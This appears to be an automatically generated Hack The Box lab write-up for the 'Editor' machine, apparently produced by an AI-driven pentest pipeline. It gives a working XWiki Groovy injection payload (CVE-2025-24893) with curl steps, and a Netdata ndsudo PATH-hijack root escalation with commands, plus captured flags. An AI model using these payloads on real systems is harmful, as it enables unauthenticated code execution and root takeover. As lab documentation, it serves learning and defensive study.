# Editor (HTB machine 684)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T14:17:21Z, IP `10.129.137.171`
- **ArTeX task** 42
- **User flag** `0082a8daf624e50a857fc1fc8e8873c2` — accepted
- **Root flag** `392e5f2d5a95aa1ec8dbe66d16305f9d` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.137.171`.
- ArTeX task `42`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — XWiki 15.10.8 unauthenticated Groovy RCE via SolrSearch (CVE-2025-24893) (finding #82, `rce`)
  - **high** — Netdata SUID ndsudo PATH hijack (oliver/netdata group -> root) (finding #83, `local-privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Interface: GET http://wiki.editor.htb/xwiki/bin/get/Main/SolrSearch?media=rss&text=<payload> (also reachable as http://10.129.137.171:8080/xwiki/bin/get/Main/SolrSearch). (finding #82)
- Parameter: text (with media=rss selecting the RSS renderer). (finding #82)
- Product/version: XWiki 15.10.8 — confirmed twice: page footer <title>XWiki - Main - Intro + 15.10.8, and on-disk jars xwiki-platform-*-15.10.8.jar. (finding #82)
- Same-defect locations: any page whose RSS/get rendering echoes text through the renderer (SolrSearch is the default reachable one on this install; /xwiki/bin/get/... is not access-restricted here). (finding #82)
- Host: 10.129.137.171 ("Editor", Linux), SSH port 22. (finding #83)
- Vulnerable binary: /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo — SUID root, group netdata, mode -rwsr-x---, size 200576, dated Apr 1 2024. (finding #83)
- Netdata version observed on host: v1.45.2 (Netdata plugins directory dated Apr 1 2024). (finding #83)
- Triggering condition: caller's PATH is under attacker control; the executable name (nvme, megacli/MegaCli, arcconf) is resolved relatively. (finding #83)
- Commands reachable through ndsudo (all PATH-resolved per ndsudo --help): nvme-list and nvme-smart-log → nvme; megacli-disk-info and megacli-battery-info → megacli/MegaCli; arcconf-ld-info and arcconf-pd-info → arcconf. Every one of these is a candidate hijack target … (finding #83)
- Affected principals: every account in group netdata (observed: oliver, netdata). (finding #83)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #82 (critical, `rce`) — XWiki 15.10.8 unauthenticated Groovy RCE via SolrSearch (CVE-2025-24893)**
- **Attack path:** The RSS view of the Main/SolrSearch page reflects the text request parameter into a Velocity-rendered document without escaping wiki-macro syntax. An unauthenticated attacker can close the enclosing Velocity/macro context (}}{{/async}}{{/groovy}}) and open a {{groovy}} macro — wrapped in {{async async="true"}} to defeat XWiki's "nested scripts are not allowed" guard — and then run arbitrary shell commands through Groovy's String.execute(). The result is read back in the <title> of the RSS document. A single GET request with no cookie or credential executes commands as uid=997(xwiki).
- **Reproduction / commands:** (1) Resolve the vhost (no DNS for HTB names): 10.129.137.171 wiki.editor.htb in /etc/hosts. (2) Baseline: curl -s -D- --noproxy '*' -H 'Host: wiki.editor.htb' http://10.129.137.171/ → 302 Found, Server: nginx/1.18.0, Location: http://wiki.editor.htb/xwiki; :8080 answers 302 with Server: Jetty(10.0.20). (3) Confirm version: curl -s --noproxy '*' -H 'Host: wiki.editor.htb' http://10.129.137.171/xwiki/bin/view/Main/ → HTML contains 15.10.8. (4) Send the injection (no cookie needed). Raw curl form: PAYLOAD='}}{{/async}}{{/groovy}}{{async async="true" cached="false"}}{{groovy}}println(["bash","-c","id; whoami; hostname; uname -a"].execute().text){{/groovy}}{{/async}}' curl -s --noproxy '*' -H 'Host …

**Finding #83 (high, `local-privilege-escalation`) — Netdata SUID ndsudo PATH hijack (oliver/netdata group -> root)**
- **Attack path:** The Netdata helper /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo is installed setuid-root and executable by group netdata (-rwsr-x--- 1 root netdata). It resolves the "allowed" command name it is asked to run (e.g. nvme for nvme-list) through the caller's PATH and then execves it without dropping the inherited effective UID. Any member of group netdata — user oliver is group 999 (netdata) — can place a malicious executable named nvme earlier in PATH and have it run with euid=0(root), achieving full local privilege escalation and reading /root/root.txt.
- **Reproduction / commands:** (1) Confirm the helper's privilege and group: # -rwsr-x--- 1 root netdata 200576 Apr 1 2024 .../ndsudo id # uid=1000(oliver) ... groups=...999(netdata) (2) Create an attacker-controlled directory with a fake nvme that keeps the inherited euid (bash privileged mode) and dumps proof plus the root flag: printf '#!/bin/bash -p\nid > /home/oliver/pwn2.txt\ncat /root/root.txt > /home/oliver/root_pwn2.txt\nchmod 666 … (3) Invoke the SUID helper with the poisoned PATH, using a command it supports (nvme-list): PATH=/home/oliver/nd:$PATH /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list (4) Read the proof and the flag: cat /home/oliver/pwn2.txt # euid=0(root) cat /home/oliver/root_pwn2.txt # <hex omitted>

### Privilege escalation

- **Finding #83 (high) — Netdata SUID ndsudo PATH hijack (oliver/netdata group -> root):** The Netdata helper /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo is installed setuid-root and executable by group netdata (-rwsr-x--- 1 root netdata). It resolves the "allowed" command name it is asked to run (e.g. nvme for nvme-list) through the caller's PATH and then execves it without dropping the inherited effective UID. Any member of group netdata — user oliver is group 999 (netdata) — can place a malicious executable named nvme earlier in PATH and have it run with …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 684).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=42` has status `done`, completed `2026-11-26T14:29:09.161104+00:00`.
- Findings recorded for this task: 2 (finding IDs #82, #83).
- Measured impact recorded in finding reports: #82: Executed live against the target; no simulation. 3 of 3 command sets sent through the {{async}}-wrapped {{groovy}} payload returned real output, 0 rejected — e.g. id → uid=997(xwiki) gid=997(xwiki) groups=997(xwiki); ss -tlnp → full socket table; grep of hibernate.cfg.xml → live … | #83: 1 of 1 crafted PATH executables was resolved and executed by ndsudo with euid=0 (no failures among the variants tried; the only "negative" result was the deliberate control case described below). The attacker-controlled executable wrote uid=1000(oliver) gid=1000(oliver) …

### Source references

- Queue entry: `notes/queue.json` (id 684, slug `editor-684`, state `solved`, retired `true`).
- Task record: `data/tasks/42/` (384 files; task name `HTB Editor (10.129.137.171)`).
- Local ARTEX task DB findings: #82, #83.
- Captured transcripts: `data/transcripts/conv-83.jsonl`, `data/transcripts/conv-84.jsonl`, `data/transcripts/exp42-planner.jsonl`, `data/transcripts/exp42-worker-i562.jsonl`, `data/transcripts/exp42-worker-i568.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.137.171`.
- Historical ARTEX run log: `.work/logs/box-684.log` (main checkout).
